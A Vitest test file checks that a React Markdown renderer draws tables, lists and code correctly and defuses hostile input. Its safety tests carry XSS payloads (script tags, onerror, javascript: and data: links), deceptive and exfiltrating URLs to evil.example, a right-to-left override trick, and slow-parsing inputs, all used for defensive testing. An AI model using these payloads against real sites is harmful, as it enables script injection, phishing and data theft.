import { render } from '@testing-library/react';
import { describe, expect, test } from 'vitest';
import { SafeMarkdown } from '@/components/molecules/SafeMarkdown/SafeMarkdown';
import { checkLink, readBlocks } from '@/utils/markdown';

const show = (text: string) => render(<SafeMarkdown text={text} />).container;

describe('shapes', () => {
  test('headings, lists, tables, code and emphasis', () => {
    const page = show(`### Budget
It is **mostly** spent, ~~not~~ *really*:

| Line | Left |
|:-----|-----:|
| Cloud \\| web | $38k |
| \`a|b\` | $96k |

1. First
   - inside
   - also
2. Second

- [x] done

> quoted **text**

\`\`\`sql
select "<b>" from budget
\`\`\`
---
End`);
    expect(page.querySelector('h2')).toHaveTextContent('Budget');
    expect(page.querySelector('strong')).toHaveTextContent('mostly');
    expect(page.querySelector('em')).toHaveTextContent('really');
    expect([...page.querySelectorAll('td')].map((cell) => cell.textContent)).toEqual([
      'Cloud | web',
      '$38k',
      'a|b',
      '$96k',
    ]);
    expect(page.querySelectorAll('ol > li')).toHaveLength(2);
    expect(page.querySelectorAll('ol ul > li')).toHaveLength(2);
    expect(page).toHaveTextContent('☑ done');
    expect(page.querySelector('blockquote strong')).toHaveTextContent('text');
    expect(page.querySelector('pre')).toHaveTextContent('select "<b>" from budget');
    expect(page.querySelector('hr')).not.toBeNull();
  });

  test('ordinary text with signs stays as it is', () => {
    const text = 'Use snake_case_names, 5 * 3 * 2, a_b, [x] and 2 < 3 | 4 `open';
    expect(show(text)).toHaveTextContent(text);
    expect(show(text).querySelector('em, a, code')).toBeNull();
  });

  test('a list after a sentence, and a loose list', () => {
    expect(readBlocks('Do this:\n- one\n- two\n\n- three\n\nDone').map(({ type }) => type)).toEqual(
      ['paragraph', 'list', 'paragraph'],
    );
  });

  test('half a table or code block, as it arrives, does no harm', () => {
    const whole =
      '| a | b |\n|---|---|\n| 1 | 2 |\n\n```js\nlet a\n```\n**bold** [x](https://a.example)';
    for (let end = 0; end <= whole.length; end += 1) show(whole.slice(0, end));
  });
});

describe('safety', () => {
  test('HTML is shown and never becomes part of the page', () => {
    const page = show('<script>alert(1)</script> <img src=x onerror=alert(1)> <a href="/">x</a>');
    expect(page.querySelector('script, img, a')).toBeNull();
    expect(page).toHaveTextContent('<script>alert(1)</script>');
  });

  test.each([
    'javascript:alert(1)',
    'JaVaScRiPt:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    'file:///C:/secret.txt',
    'vbscript:x',
    '/chat',
    'https://bank.example@evil.example',
  ])('%s cannot be opened', (address) => {
    expect(checkLink(address).href).toBeNull();
    const page = show(`[Read this](${address})`);
    expect(page.querySelector('a')).toBeNull();
    expect(page).toHaveTextContent(/^Read this ⊘ link blocked$/);
  });

  test('a link shows where it really leads, and tells nothing about this page', () => {
    const page = show('[www.bank.example](https://evil.example/login)');
    const link = page.querySelector('a');
    expect(page).toHaveTextContent('(evil.example)');
    expect(link).toHaveAttribute('rel', expect.stringContaining('noreferrer'));
    expect(show('See https://a.example/x.').querySelector('a')).toHaveAttribute(
      'href',
      'https://a.example/x',
    );
  });

  test('an image is not loaded, because that would tell somebody', () => {
    const page = show('![chart](https://evil.example/?secret=1)');
    expect(page.querySelector('img, a')).toBeNull();
    expect(page).toHaveTextContent('Image: chart ⊘ link blocked');
  });

  test('letters that turn the text around are taken out', () => {
    expect(show('safe\u202Etxt.exe').textContent).toBe('safetxt.exe');
  });

  test('a hostile text does not block the page', () => {
    const started = performance.now();
    for (const sign of ['*', '_', '`', '[', '![', '**a ', '> ', '- ', '| ', '[a](', '~~', '  - ']) {
      show(sign.repeat(100_000 / sign.length));
      show(`${sign}\n`.repeat(2_000));
    }
    expect(performance.now() - started).toBeLessThan(20_000);
  }, 60_000);
});
